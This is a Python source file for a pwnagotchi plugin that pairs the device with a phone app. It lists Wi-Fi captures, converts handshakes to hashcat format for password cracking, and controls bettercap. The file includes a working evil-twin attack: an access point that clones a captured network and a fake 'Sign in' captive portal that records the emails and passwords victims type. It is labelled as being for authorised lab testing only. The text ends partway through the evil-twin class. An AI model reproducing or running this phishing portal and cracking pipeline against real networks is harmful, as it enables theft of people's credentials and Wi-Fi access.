"""Gotchi Dock: links a pwnagotchi to the Gotchi Dock Android app.

As a pwnagotchi plugin, put this file in the custom plugins directory.
As a command (run as root):

    python3 gotchidock.py install-boot   install the boot progress service
    python3 gotchidock.py remove-boot    remove it
    python3 gotchidock.py code           print the pairing code being shown
    python3 gotchidock.py forget         forget every paired phone

Standard library only. Protocol: docs/PROTOCOL.md.
"""
import base64
import collections
import hashlib
import hmac
import http.client
import http.server
import json
import logging
import math
import os
import queue
import random
import re
import secrets
import select
import shutil
import socket
import ssl
import stat
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse

VERSION = "0.6.0"
PROTOCOL = 1
PORT = 47800
STATE_DIR = "/etc/pwnagotchi/gotchidock"
CODE_FILE = "/run/gotchidock-code"
LIB_DIR = "/usr/local/lib/gotchidock"
UNIT = "/etc/systemd/system/gotchidock-boot.service"

MAX_LINE = 16 * 1024
MAX_OUT = 1024 * 1024
MAX_FACE = 384 * 1024
MAX_DEPTH = 8
SILENCE = 45
PAIR_TTL = 120
PAIR_TRIES = 3
PAIR_LOCK = 600
GPS_MAX_AGE = 30
LATE_FIX = 30
ROGUE_LIMIT = 300
ROGUE_READ = 2 * 1024 * 1024
# The evil-twin captive portal. The plugin owns this folder and page; neither
# the path nor the address is ever taken from the phone, so the commands that
# reference them stay as fixed as every other one sent to bettercap.
PORTAL_DIR = os.path.join(STATE_DIR, "portal")
PORTAL_ADDR = "10.0.0.1"
PORTAL_HTML = (
    "<!doctype html><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Sign in</title>"
    "<style>body{font:16px system-ui;margin:0;display:grid;place-items:center;"
    "min-height:100vh;background:#0b0b0c;color:#e6e6e6}main{max-width:20rem;"
    "padding:2rem;text-align:center}input,button{width:100%;margin:.4rem 0;"
    "padding:.7rem;border-radius:.6rem;border:1px solid #333;background:#161618;"
    "color:inherit;box-sizing:border-box}button{background:#3b5bdb;border:0}"
    "</style><main><h1>Wi-Fi</h1><p>Sign in to continue.</p>"
    "<form method=post action=/login><input name=u placeholder=Email autocomplete=off>"
    "<input name=p type=password placeholder=Password autocomplete=off>"
    "<button>Connect</button></form></main>\n")
PORTAL_DONE = (
    "<!doctype html><meta charset=utf-8>"
    "<meta name=viewport content='width=device-width,initial-scale=1'>"
    "<title>Connecting</title>"
    "<style>body{font:16px system-ui;margin:0;display:grid;place-items:center;"
    "min-height:100vh;background:#0b0b0c;color:#e6e6e6;text-align:center}"
    "</style><main><h1>Connecting\u2026</h1><p>One moment.</p></main>\n")

# The real evil twin: a managed-mode AP served by hostapd and dnsmasq, on a
# virtual interface added to the monitor radio's phy. Addresses and names are
# fixed here; nothing in them ever comes from the phone.
TWIN_DIR = os.path.join(STATE_DIR, "twin")
TWIN_IFACE = "gd-ap0"
TWIN_CIDR = PORTAL_ADDR + "/24"
TWIN_RANGE = ("10.0.0.10", "10.0.0.200")
TWIN_NAT_CHAIN = "GOTCHIDOCK"
TWIN_CAPTURE_MAX = 50
TWIN_QUERY_MAX = 50
TWIN_CLIENT_MAX = 64

log = logging.getLogger("gotchidock")


class Closed(Exception):
    """The session is over. The message is for the log."""


class RogueError(Exception):
    """A refused lab-only Rogue AP request. `code` is the protocol error code."""

    def __init__(self, code):
        super().__init__(code)
        self.code = code


# ---------------------------------------------------------------- messages

def _reject(_):
    raise ValueError("number out of range")


def decode(line):
    """Parse one untrusted line into a dict with a string `t`."""
    depth = 0
    quoted = escaped = False
    for c in line:
        if quoted:
            if escaped:
                escaped = False
            elif c == 0x5C:
                escaped = True
            elif c == 0x22:
                quoted = False
        elif c == 0x22:
            quoted = True
        elif c in b"[{":
            depth += 1
            if depth > MAX_DEPTH:
                raise ValueError("nested too deep")
        elif c in b"]}":
            depth -= 1
    msg = json.loads(line.decode("utf-8"), parse_constant=_reject)
    if not isinstance(msg, dict) or not isinstance(msg.get("t"), str):
        raise ValueError("not a message")
    return msg


def number(msg, key, low, high):
    v = msg.get(key)
    if isinstance(v, bool) or not isinstance(v, (int, float)) or not low <= v <= high:
        return None
    return v if math.isfinite(v) else None


_CONTROL = re.compile(r"\x1b\[[0-?]*[ -/]*[@-~]|\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)?|\x1b.?"
                      r"|[\x00-\x08\x0b-\x1f\x7f-\x9f\u200e\u200f\u202a-\u202e\u2066-\u2069]")


def clean(text, limit=1000):
    text = _CONTROL.sub("", str(text).replace("\t", "    "))
    return text if len(text) <= limit else text[:limit] + "…"


# ---------------------------------------------------------------- SRP-6a, RFC 5054

N3072 = int("""
FFFFFFFFFFFFFFFFC90FDAA22168C234C4C6628B80DC1CD129024E088A67CC74020BBEA63B139B22
514A08798E3404DDEF9519B3CD3A431B302B0A6DF25F14374FE1356D6D51C245E485B576625E7EC6
F44C42E9A637ED6B0BFF5CB6F406B7EDEE386BFB5A899FA5AE9F24117C4B1FE649286651ECE45B3D
C2007CB8A163BF0598DA48361C55D39A69163FA8FD24CF5F83655D23DCA3AD961C62F356208552BB
9ED529077096966D670C354E4ABC9804F1746C08CA18217C32905E462E36CE3BE39E772C180E8603
9B2783A2EC07A28FB5C55DF06F4C52C9DE2BCBF6955817183995497CEA956AE515D2261898FA0510
15728E5A8AAAC42DAD33170D04507A33A85521ABDF1CBA64ECFB850458DBEF0A8AEA71575D060C7D
B3970F85A6E1E4C7ABF5AE8CDB0933D71E8C94E04A25619DCEE3D2261AD2EE6BF12FFA06D98A0864
D87602733EC86A64521F2B18177B200CBBE117577A615D6C770988C0BAD946E208E24FA074E5AB31
43DB5BFCE0FD108E4B82D120A93AD2CAFFFFFFFFFFFFFFFF""".replace("\n", ""), 16)


class Srp:
    """Group and hash of an SRP-6a exchange."""

    def __init__(self, n=N3072, g=5, digest=hashlib.sha256):
        self.n, self.g, self.digest = n, g, digest
        self.size = (n.bit_length() + 7) // 8
        self.k = int.from_bytes(self.h(self.pad(n), self.pad(g)), "big")

    def h(self, *parts):
        d = self.digest()
        for p in parts:
            d.update(p)
        return d.digest()

    def pad(self, i):
        return i.to_bytes(self.size, "big")

    def x(self, user, password, salt):
        return int.from_bytes(self.h(salt, self.h(user + b":" + password)), "big")

    def u(self, A, B):
        return int.from_bytes(self.h(self.pad(A), self.pad(B)), "big")

    def B(self, v, b):
        return (self.k * v + pow(self.g, b, self.n)) % self.n

    def server_secret(self, A, B, v, b):
        if not 0 < A < self.n:
            raise ValueError("bad A")
        u = self.u(A, B)
        if u == 0:
            raise ValueError("bad u")
        return pow(A * pow(v, u, self.n), b, self.n)

    def client_secret(self, A, B, x, a):
        if not 0 < B < self.n:
            raise ValueError("bad B")
        u = self.u(A, B)
        if u == 0:
            raise ValueError("bad u")
        base = (B - self.k * pow(self.g, x, self.n)) % self.n
        return pow(base, a + u * x, self.n)


def confirmations(srp, secret, cert_hash, A, B, salt):
    key = srp.h(srp.pad(secret))
    t = srp.h(b"gotchidock-pair-v1", cert_hash, srp.pad(A), srp.pad(B), salt)
    return (hmac.new(key, b"phone" + t, hashlib.sha256).digest(),
            hmac.new(key, b"pi" + t, hashlib.sha256).digest())


class PairingGate:
    """Counts failures across connections."""

    def __init__(self, clock=time.monotonic):
        self.clock, self.failures, self.locked_until = clock, 0, 0

    def wait(self):
        return max(0, math.ceil(self.locked_until - self.clock()))

    def started(self):
        """An attempt counts as failed until it succeeds."""
        self.failures += 1
        if self.failures >= PAIR_TRIES:
            self.failures = 0
            self.locked_until = self.clock() + PAIR_LOCK
            return 0
        return PAIR_TRIES - self.failures

    def succeeded(self):
        self.failures, self.locked_until = 0, 0


# ---------------------------------------------------------------- paired phones

class State:
    def __init__(self, path, readonly=False):
        self.path, self.readonly = path, readonly
        self.lock = threading.Lock()
        self.load()

    def load(self):
        try:
            with open(self.path) as fp:
                data = json.load(fp)
            self.id = data["id"]
            self.phones = {p["cert"]: p["token"] for p in data["phones"]}
        except FileNotFoundError:
            self.id, self.phones = secrets.token_hex(8), {}

    def add(self, cert, token):
        with self.lock:
            self.phones[cert] = token
            self.save()

    def remove(self, cert):
        with self.lock:
            self.phones.pop(cert, None)
            self.save()

    def save(self):
        if self.readonly:
            return
        folder = os.path.dirname(self.path)
        os.makedirs(folder, mode=0o700, exist_ok=True)
        tmp = self.path + ".new"
        fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o600)
        with os.fdopen(fd, "w") as fp:
            json.dump({"id": self.id,
                       "phones": [{"cert": c, "token": t} for c, t in self.phones.items()]}, fp)
            fp.flush()
            os.fsync(fp.fileno())
        os.replace(tmp, self.path)


# ---------------------------------------------------------------- captures

def hcx_tool():
    """hcxpcapngtool, if installed, converts a capture to hashcat's 22000 format."""
    return shutil.which("hcxpcapngtool")


class Captures:
    """Capture files, addressed by an identifier derived from their name."""

    EXT = (".pcapng", ".pcap")
    CHUNK = 48 * 1024
    KIND_READ = 256 * 1024
    HCX_TIMEOUT = 30
    HCX_MAX = 256 * 1024

    def __init__(self, folder):
        self.folder = folder
        self.stamp = None
        self.items = {}
        self.kinds = {}

    @staticmethod
    def ident(name):
        return hashlib.sha256(name.encode("utf-8", "surrogateescape")).hexdigest()[:16]

    def scan(self):
        try:
            stamp = os.stat(self.folder).st_mtime_ns
        except OSError:
            self.items = {}
            return self.items
        if stamp != self.stamp:
            found = {}
            with os.scandir(self.folder) as it:
                for e in it:
                    if e.name.endswith(self.EXT) and e.is_file(follow_symlinks=False):
                        found[self.ident(e.name)] = e.name
            names = set(found.values())
            # Keep a classification only while its file is here and was settled.
            self.kinds = {n: k for n, k in self.kinds.items() if n in names and k is not None}
            self.items, self.stamp = found, stamp
        return self.items

    def kind(self, name):
        if name in self.kinds:
            return self.kinds[name]
        result = None
        try:
            with self.open(name) as fp:
                result = capture_kind(name, fp.read(self.KIND_READ))
        except OSError:
            pass
        if len(self.kinds) >= 512:
            self.kinds.clear()
        self.kinds[name] = result
        return result

    def describe(self, ident, name):
        try:
            st = os.lstat(os.path.join(self.folder, name))
        except OSError:
            return None
        return {"id": ident, "name": clean(os.path.splitext(name)[0], 80), "size": st.st_size,
                "ext": os.path.splitext(name)[1], "kind": self.kind(name),
                "time": int(st.st_mtime), "gps": self.position(name)}

    def position(self, name):
        try:
            with self.open(os.path.splitext(name)[0] + ".gps.json") as fp:
                d = json.loads(fp.read(8192))
            lat, lon = float(d["Latitude"]), float(d["Longitude"])
            if (lat or lon) and abs(lat) <= 90 and abs(lon) <= 180:
                return {"lat": lat, "lon": lon}
        except (OSError, ValueError, KeyError, TypeError):
            pass
        return None

    def open(self, name):
        fd = os.open(os.path.join(self.folder, name), os.O_RDONLY | os.O_NOFOLLOW | os.O_NONBLOCK)
        if not stat.S_ISREG(os.fstat(fd).st_mode):
            os.close(fd)
            raise OSError("not a file")
        return os.fdopen(fd, "rb")

    def page(self, offset, count=50):
        rows = []
        for ident, name in self.scan().items():
            try:
                rows.append((os.lstat(os.path.join(self.folder, name)).st_mtime, ident, name))
            except OSError:
                pass
        rows.sort(reverse=True)
        items = [self.describe(i, n) for _, i, n in rows[offset:offset + count]]
        return {"items": [i for i in items if i], "total": len(rows)}

    def read(self, ident, offset):
        name = self.scan().get(ident)
        if name is None:
            raise KeyError(ident)
        with self.open(name) as fp:
            size = os.fstat(fp.fileno()).st_size
            fp.seek(offset)
            return {"data": base64.b64encode(fp.read(self.CHUNK)).decode(), "size": size}

    def delete(self, ident):
        name = self.scan().get(ident)
        if name is None:
            raise KeyError(ident)
        os.unlink(os.path.join(self.folder, name))
        try:
            os.unlink(os.path.join(self.folder, os.path.splitext(name)[0] + ".gps.json"))
        except FileNotFoundError:
            pass
        self.stamp = None

    def convert(self, ident):
        """Run hcxpcapngtool over one capture and return its hashcat 22000 lines."""
        name = self.scan().get(ident)
        if name is None:
            raise KeyError(ident)
        tool = hcx_tool()
        if tool is None:
            raise RogueError("unavailable")
        fd, out = tempfile.mkstemp(suffix=".22000")
        os.close(fd)
        try:
            # A fixed command over one known file: no shell, no network, bounded time.
            subprocess.run([tool, "-o", out, os.path.join(self.folder, name)],
                           timeout=self.HCX_TIMEOUT, stdin=subprocess.DEVNULL,
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=False)
            with open(out, "rb") as fp:
                data = fp.read(self.HCX_MAX + 1)
        except subprocess.TimeoutExpired:
            raise RogueError("failed")
        finally:
            try:
                os.unlink(out)
            except OSError:
                pass
        lines = [ln for ln in data[:self.HCX_MAX].decode("ascii", "replace").splitlines() if ln.strip()]
        if not lines:
            raise RogueError("no_hash")
        return {"hashes": "\n".join(lines), "count": len(lines), "truncated": len(data) > self.HCX_MAX}


def write_position(capture, fix):
    """Write <capture>.gps.json. A full or read-only card must not end the session."""
    try:
        return _write_position(capture, fix)
    except OSError as e:
        log.warning("[gotchidock] position not saved: %s", e)
        return False


def _write_position(capture, fix):
    """The keys are those of the stock gps plugin."""
    path = os.path.splitext(capture)[0] + ".gps.json"
    try:
        if time.time() - os.stat(path).st_mtime < 60:
            return False  # the gps plugin just wrote it
    except OSError:
        pass
    tmp = path + ".new"
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC | os.O_NOFOLLOW, 0o644)
    with os.fdopen(fd, "w") as fp:
        json.dump({"Updated": fix["time"], "Latitude": fix["lat"], "Longitude": fix["lon"],
                   "Altitude": fix["alt"] or 0.0, "Accuracy": fix["acc"], "Speed": fix["speed"],
                   "FixQuality": "1", "NumSatellites": 0, "HDOP": 0.0, "GeoidSeparation": 0.0}, fp)
    os.replace(tmp, path)
    return True


_TIME = re.compile(r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d(\.\d{1,9})?(Z|[+-]\d\d:\d\d)\Z")


def parse_fix(msg):
    """Validate a `gps` message. Returns a fix or None."""
    lat, lon = number(msg, "lat", -90, 90), number(msg, "lon", -180, 180)
    age = number(msg, "age", 0, GPS_MAX_AGE * 1000)
    when = msg.get("time")
    if lat is None or lon is None or age is None or (lat == 0 and lon == 0):
        return None
    if not isinstance(when, str) or not _TIME.match(when):
        return None
    return {"lat": lat, "lon": lon, "time": when, "alt": number(msg, "alt", -1000, 20000),
            "acc": number(msg, "acc", 0, 100000), "speed": number(msg, "speed", 0, 500),
            "at": time.monotonic() - age / 1000}


# ---------------------------------------------------------------- rogue AP

_CHANNELS_5G = frozenset((36, 40, 44, 48, 52, 56, 60, 64, 68, 72, 76, 80, 100, 104, 108,
                          112, 116, 120, 124, 128, 132, 136, 140, 144, 149, 153, 157, 161,
                          165, 169, 173, 177))


def channel_freq(channel):
    """The same mapping as bettercap's Dot11Chan2Freq; 0 means invalid."""
    if not isinstance(channel, int) or isinstance(channel, bool):
        return 0
    if 1 <= channel <= 13:
        return ((channel - 1) * 5) + 2412
    if channel == 14:
        return 2484
    if channel in _CHANNELS_5G:
        return ((channel - 7) * 5) + 5035
    if 17 <= channel <= 253:
        return ((channel - 1) * 5) + 5955
    return 0


def freq_channel(freq):
    if not isinstance(freq, int) or freq <= 0:
        return 0
    if 2412 <= freq <= 2472 and (freq - 2412) % 5 == 0:
        return ((freq - 2412) // 5) + 1
    if freq == 2484:
        return 14
    if 5035 <= freq <= 5865 and (freq - 5035) % 5 == 0:
        return ((freq - 5035) // 5) + 7
    if 5875 <= freq <= 5895:
        return 177
    if 5955 <= freq <= 7115 and (freq - 5955) % 5 == 0:
        return ((freq - 5955) // 5) + 1
    return 0


def _radiotap_freq(header):
    if len(header) < 8:
        return None
    off, present = 4, []
    while True:
        if off + 4 > len(header):
            return None
        word = struct.unpack_from("<I", header, off)[0]
        off += 4
        present.append(word)
        if not word & 0x80000000:
            break
        if len(present) >= 4:
            return None
    bits = present[0]
    if not bits & (1 << 3):
        return None
    if bits & (1 << 0):
        off = (off + 7) & ~7
        off += 8
    if bits & (1 << 1):
        off += 1
    if bits & (1 << 2):
        off += 1
    off = (off + 1) & ~1
    if off + 4 > len(header):
        return None
    return struct.unpack_from("<H", header, off)[0]


def _pcap_packets(data):
    if data[:4] in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1"):
        endian = "<"
    else:
        endian = ">"
    if len(data) < 24:
        return
    linktype = struct.unpack_from(endian + "I", data, 20)[0]
    pos, count, size = 24, 0, len(data)
    while pos + 16 <= size and count < ROGUE_LIMIT:
        incl = struct.unpack_from(endian + "I", data, pos + 8)[0]
        pos += 16
        if incl > size - pos:
            break
        yield linktype, data[pos:pos + incl]
        pos += incl
        count += 1


def _pcapng_packets(data):
    pos, endian, interfaces, count, size = 0, "<", [], 0, len(data)
    while pos + 12 <= size and count < ROGUE_LIMIT:
        if data[pos:pos + 4] == b"\x0a\x0d\x0d\x0a":
            bom = data[pos + 8:pos + 12]
            if bom == b"\x4d\x3c\x2b\x1a":
                endian = "<"
            elif bom == b"\x1a\x2b\x3c\x4d":
                endian = ">"
            else:
                break
            block_len = struct.unpack_from(endian + "I", data, pos + 4)[0]
            if block_len < 28 or block_len % 4 or pos + block_len > size:
                break
            if struct.unpack_from(endian + "I", data, pos + block_len - 4)[0] != block_len:
                break
            interfaces = []
            pos += block_len
            continue
        block_type, block_len = struct.unpack_from(endian + "II", data, pos)
        if block_len < 12 or block_len % 4 or pos + block_len > size:
            break
        if struct.unpack_from(endian + "I", data, pos + block_len - 4)[0] != block_len:
            break
        body, body_len = pos + 8, block_len - 12
        if block_type == 1 and body_len >= 8:
            interfaces.append(struct.unpack_from(endian + "H", data, body)[0])
        elif block_type == 6 and body_len >= 20:
            iface = struct.unpack_from(endian + "I", data, body)[0]
            cap = struct.unpack_from(endian + "I", data, body + 12)[0]
            if iface < len(interfaces) and cap <= body_len - 20:
                yield interfaces[iface], data[body + 20:body + 20 + cap]
                count += 1
        elif block_type == 3 and body_len >= 4 and interfaces:
            cap = min(struct.unpack_from(endian + "I", data, body)[0], body_len - 4)
            if cap > 0:
                yield interfaces[0], data[body + 4:body + 4 + cap]
                count += 1
        elif block_type == 2 and body_len >= 20:
            iface = struct.unpack_from(endian + "H", data, body)[0]
            cap = struct.unpack_from(endian + "I", data, body + 12)[0]
            if iface < len(interfaces) and cap <= body_len - 20:
                yield interfaces[iface], data[body + 20:body + 20 + cap]
                count += 1
        pos += block_len


def _frames(data):
    if data[:4] == b"\x0a\x0d\x0d\x0a":
        yield from _pcapng_packets(data)
    elif data[:4] in (b"\xd4\xc3\xb2\xa1", b"\x4d\x3c\xb2\xa1",
                      b"\xa1\xb2\xc3\xd4", b"\xa1\xb2\x3c\x4d"):
        yield from _pcap_packets(data)


def rogue_ap_info(name, data):
    """Find a beacon in a capture file. Returns its SSID, BSSID and channel, or None."""
    match = re.search(r"_([0-9a-fA-F]{12})$", os.path.splitext(name)[0])
    file_bssid = match.group(1).lower() if match and valid_bssid_hex(match.group(1)) else None
    for linktype, frame in _frames(data):
        if linktype == 127:
            if len(frame) < 8:
                continue
            rt_len = struct.unpack_from("<H", frame, 2)[0]
            if rt_len < 8 or rt_len > len(frame):
                continue
            freq = _radiotap_freq(frame[:rt_len])
            dot11 = frame[rt_len:]
        elif linktype == 105:
            freq, dot11 = None, frame
        else:
            continue
        if len(dot11) < 36:
            continue
        fc = dot11[0]
        if ((fc >> 2) & 3) != 0 or (fc >> 4) not in (5, 8):
            continue
        ssid, channel = None, None
        pos, end = 36, len(dot11)
        while pos + 2 <= end:
            tag, length = dot11[pos], dot11[pos + 1]
            pos += 2
            if length > end - pos:
                break
            value = dot11[pos:pos + length]
            pos += length
            if tag == 0 and ssid is None:
                ssid = value
            elif tag == 3 and length == 1 and channel is None:
                channel = value[0]
            elif tag == 61 and length >= 2 and channel is None:
                channel = value[0]
        if ssid is None or not 1 <= len(ssid) <= 32:
            continue
        if not channel:
            channel = freq_channel(freq)
        if not channel or channel_freq(channel) == 0:
            continue
        bssid_hex = file_bssid or dot11[16:22].hex()
        if not valid_bssid_hex(bssid_hex):
            continue
        return {"ssid": ssid.decode("utf-8", "replace"),
                "bssid": format_bssid(bssid_hex),
                "channel": channel}
    return None


# Names phones give their personal hotspot. A heuristic hint, nothing more.
_HOTSPOT = re.compile(
    r"iphone|ipad|android|pixel|galaxy|redmi|oneplus|honor|huawei|xperia|"
    r"moto ?g|motorola|oppo|vivo|realme|mifi|nothing phone|samsung|"
    r"hotspot|tether|partage de",
    re.IGNORECASE)

# Network kinds reported next to a capture. "secure" is the default WPA/WPA2/WPA3 home network.
CAPTURE_KINDS = ("hotspot", "open", "secure", "enterprise", "hidden")


def _akm_enterprise(ie, base):
    """True if a security element advertises an 802.1X (enterprise) AKM."""
    try:
        pos = base + 2 + 4  # skip the OUI/version prefix and the group cipher
        pw = struct.unpack_from("<H", ie, pos)[0]
        pos += 2 + 4 * pw
        count = struct.unpack_from("<H", ie, pos)[0]
        pos += 2
        for _ in range(min(count, 16)):
            if pos + 4 > len(ie):
                break
            oui, typ = ie[pos:pos + 3], ie[pos + 3]
            pos += 4
            if oui == b"\x00\x0f\xac" and typ in (1, 3, 5, 11, 12, 13):
                return True
            if oui == b"\x00\x50\xf2" and typ == 1:
                return True
    except (struct.error, IndexError):
        pass
    return False


def capture_kind(name, data):
    """Classify a capture's network from its first beacon, or None if unknown."""
    for linktype, frame in _frames(data):
        if linktype == 127:
            if len(frame) < 8:
                continue
            rt_len = struct.unpack_from("<H", frame, 2)[0]
            if rt_len < 8 or rt_len > len(frame):
                continue
            dot11 = frame[rt_len:]
        elif linktype == 105:
            dot11 = frame
        else:
            continue
        if len(dot11) < 36:
            continue
        fc = dot11[0]
        if ((fc >> 2) & 3) != 0 or (fc >> 4) not in (5, 8):
            continue
        privacy = bool(struct.unpack_from("<H", dot11, 34)[0] & 0x10)
        ssid, rsn, wpa, enterprise = None, False, False, False
        pos, end = 36, len(dot11)
        while pos + 2 <= end:
            tag, length = dot11[pos], dot11[pos + 1]
            pos += 2
            if length > end - pos:
                break
            value = dot11[pos:pos + length]
            pos += length
            if tag == 0 and ssid is None:
                ssid = value
            elif tag == 48:
                rsn = True
                if _akm_enterprise(value, 0):
                    enterprise = True
            elif tag == 221 and value[:4] == b"\x00\x50\xf2\x01":
                wpa = True
                if _akm_enterprise(value, 4):
                    enterprise = True
        if ssid is None:
            continue
        text = ssid.decode("utf-8", "replace").strip()
        if not text:
            return "hidden"
        if _HOTSPOT.search(text):
            return "hotspot"
        if enterprise:
            return "enterprise"
        if not privacy and not rsn and not wpa:
            return "open"
        return "secure"
    # A handshake capture often carries no beacon at all. Fall back to the file
    # name, which pwnagotchi writes as ESSID_BSSID, and to the handshake itself:
    # an EAPOL frame only exists on an encrypted network.
    base = os.path.splitext(name)[0]
    match = re.search(r"_([0-9a-fA-F]{12})$", base)
    ssid = base[:match.start()] if match else base
    if match and not ssid:
        return "hidden"
    if ssid and _HOTSPOT.search(ssid):
        return "hotspot"
    if b"\xaa\xaa\x03\x00\x00\x00\x88\x8e" in data:
        return "secure"
    return None


def valid_bssid_hex(hex_text):
    if not isinstance(hex_text, str) or not re.fullmatch(r"[0-9a-fA-F]{12}", hex_text):
        return False
    raw = bytes.fromhex(hex_text)
    if raw in (b"\x00" * 6, b"\xff" * 6):
        return False
    return not raw[0] & 1


def format_bssid(hex_text):
    return ":".join(hex_text[i:i + 2] for i in range(0, 12, 2)).lower()


def rogue_target(name, data=None):
    """The access point address of a capture, from its name or first beacon."""
    match = re.search(r"_([0-9a-fA-F]{12})$", os.path.splitext(name)[0])
    if match and valid_bssid_hex(match.group(1)):
        return format_bssid(match.group(1))
    if data:
        info = rogue_ap_info(name, data)
        if info:
            return info["bssid"]
    return None


def rogue_value(text):
    """Quote a value for bettercap's command parser, or None if it cannot be safe."""
    if not isinstance(text, str) or not text or text != text.strip():
        return None
    if any(ord(c) < 0x20 or ord(c) == 0x7f for c in text):
        return None
    raw = text.encode("utf-8")
    if len(raw) > 32:
        return None
    if '""' in text or "''" in text or "<empty>" in text:
        return None
    if '"' not in text:
        return '"' + text + '"'
    if "'" not in text:
        return "'" + text + "'"
    return None


class BettercapError(Exception):
    def __init__(self, reason):
        super().__init__(reason)
        self.reason = reason


class Bettercap:
    """The local bettercap REST API. Only fixed commands built here are sent."""

    def __init__(self, host="127.0.0.1", scheme="http", port=8081,
                 username="pwnagotchi", password="pwnagotchi"):
        self.host, self.scheme, self.port = host, scheme, int(port)
        self.username, self.password = username, password

    def call(self, method, path, body=None, timeout=4):
        auth = base64.b64encode(("%s:%s" % (self.username, self.password)).encode()).decode()
        headers = {"Authorization": "Basic " + auth}
        data = None
        if body is not None:
            data = json.dumps(body, separators=(",", ":")).encode()
            headers["Content-Type"] = "application/json"
        if self.scheme == "https":
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            conn = http.client.HTTPSConnection(self.host, self.port, timeout=timeout, context=ctx)
        else:
            conn = http.client.HTTPConnection(self.host, self.port, timeout=timeout)
        try:
            conn.request(method, path, body=data, headers=headers)
            resp = conn.getresponse()
            raw = resp.read(1024 * 1024 + 1)
            if resp.status != 200 or len(raw) > 1024 * 1024:
                command = method == "POST" and path == "/api/session" and resp.status == 400
                raise BettercapError("command" if command else "status")
            try:
                return json.loads(raw.decode("utf-8"))
            except (ValueError, UnicodeDecodeError):
                raise BettercapError("json")
        except (OSError, http.client.HTTPException) as e:
            raise BettercapError(type(e).__name__)
        finally:
            conn.close()

    def modules(self, timeout=2):
        data = self.call("GET", "/api/session/modules", timeout=timeout)
        if not isinstance(data, list):
            raise BettercapError("modules")
        return data

    def wifi(self, timeout=2):
        data = self.call("GET", "/api/session/wifi", timeout=timeout)
        if not isinstance(data, dict) or not isinstance(data.get("aps"), list):
            raise BettercapError("wifi")
        return data

    def run(self, command, timeout=4):
        data = self.call("POST", "/api/session", {"cmd": command}, timeout=timeout)
        if not isinstance(data, dict) or not data.get("success"):
            raise BettercapError("command")
        return data


class System:
    """The privileged host commands the evil twin needs, as fixed argv (no shell).

    pwnagotchi runs as root, so these run directly. A fake stands in for it in tests."""

    def run(self, argv, timeout=8):
        return subprocess.run(list(argv), timeout=timeout, check=True, stdin=subprocess.DEVNULL,
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE)

    def try_run(self, argv, timeout=8):
        try:
            self.run(argv, timeout=timeout)
            return True
        except (OSError, subprocess.SubprocessError):
            return False

    def output(self, argv, timeout=6):
        try:
            return self.run(argv, timeout=timeout).stdout.decode("utf-8", "replace")
        except (OSError, subprocess.SubprocessError):
            return ""

    def spawn(self, argv):
        return subprocess.Popen(list(argv), stdin=subprocess.DEVNULL,
                                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def which(self, name):
        return shutil.which(name)

    def tail_text(self, path, limit=256 * 1024):
        try:
            with open(path, "rb") as fp:
                try:
                    fp.seek(max(0, os.fstat(fp.fileno()).st_size - limit))
                except OSError:
                    pass
                return fp.read(limit).decode("utf-8", "replace")
        except OSError:
            return ""


class Portal:
    """A tiny captive-portal server. It serves one fixed page and records what is typed.

    Submissions are kept in memory only, so the operator of an authorised test can see
    that a client reached the portal and what it would have handed over. Nothing is
    written to disk and nothing leaves the Pi but the paired phone's own channel."""

    def __init__(self):
        self.captured = collections.deque(maxlen=TWIN_CAPTURE_MAX)
        self.lock = threading.Lock()
        self.httpd = None
        self.thread = None

    def record(self, ip, user, password):
        if not user and not password:
            return
        with self.lock:
            self.captured.append({"time": int(time.time()), "ip": clean(ip, 45),
                                  "user": clean(user, 128), "pass": clean(password, 128)})

    def snapshot(self):
        with self.lock:
            return [dict(c) for c in self.captured]

    def _handler(self):
        portal = self

        class Handler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *args):
                pass

            def _page(self, body):
                raw = body.encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(raw)))
                self.send_header("Connection", "close")
                self.end_headers()
                self.wfile.write(raw)

            def do_GET(self):
                self._page(PORTAL_HTML)

            def do_POST(self):
                try:
                    length = min(4096, max(0, int(self.headers.get("Content-Length") or 0)))
                except ValueError:
                    length = 0
                raw = self.rfile.read(length) if length else b""
                fields = urllib.parse.parse_qs(raw.decode("utf-8", "replace"))
                ip = self.client_address[0] if self.client_address else ""
                portal.record(ip, (fields.get("u") or [""])[0], (fields.get("p") or [""])[0])
                self._page(PORTAL_DONE)

        return Handler

    def start(self, address=PORTAL_ADDR, port=80):
        self.httpd = http.server.ThreadingHTTPServer((address, port), self._handler())
        self.httpd.daemon_threads = True
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self.thread.start()

    def stop(self):
        httpd = self.httpd
        self.httpd, self.thread = None, None
        if httpd is not None:
            try:
                httpd.shutdown()
                httpd.server_close()
            except Exception:
                pass


class EvilTwin:
    """A real evil twin on the monitor radio: a hostapd AP with dnsmasq DHCP/DNS and a
    captive portal, for authorised lab testing only.

    It adds a managed-mode virtual interface on the monitor interface's phy, so bettercap
    keeps the radio for recon on the twin's locked channel. Every command and file is
    fixed here; only the SSID, BSSID and channel of the chosen capture vary, and each is
    validated first. The AP is open, since an open SSID with a captive portal is what a
    client falls into; the portal records the password it is given."""

    QUERY = re.compile(r"query\[[^\]]+\] (\S+) from ")
    STATION = re.compile(r"Station ([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})")

    def __init__(self, monif, system=None, iface=TWIN_IFACE, portal=None, twin_dir=TWIN_DIR, settle=1.5):
        self.monif = monif
        self.system = system or System()
        self.iface = iface
        self.portal = portal if portal is not None else Portal()
        self.settle = settle
        self.dir = twin_dir
        self.LEASES = os.path.join(twin_dir, "leases")
        self.DNS_LOG = os.path.join(twin_dir, "dns.log")
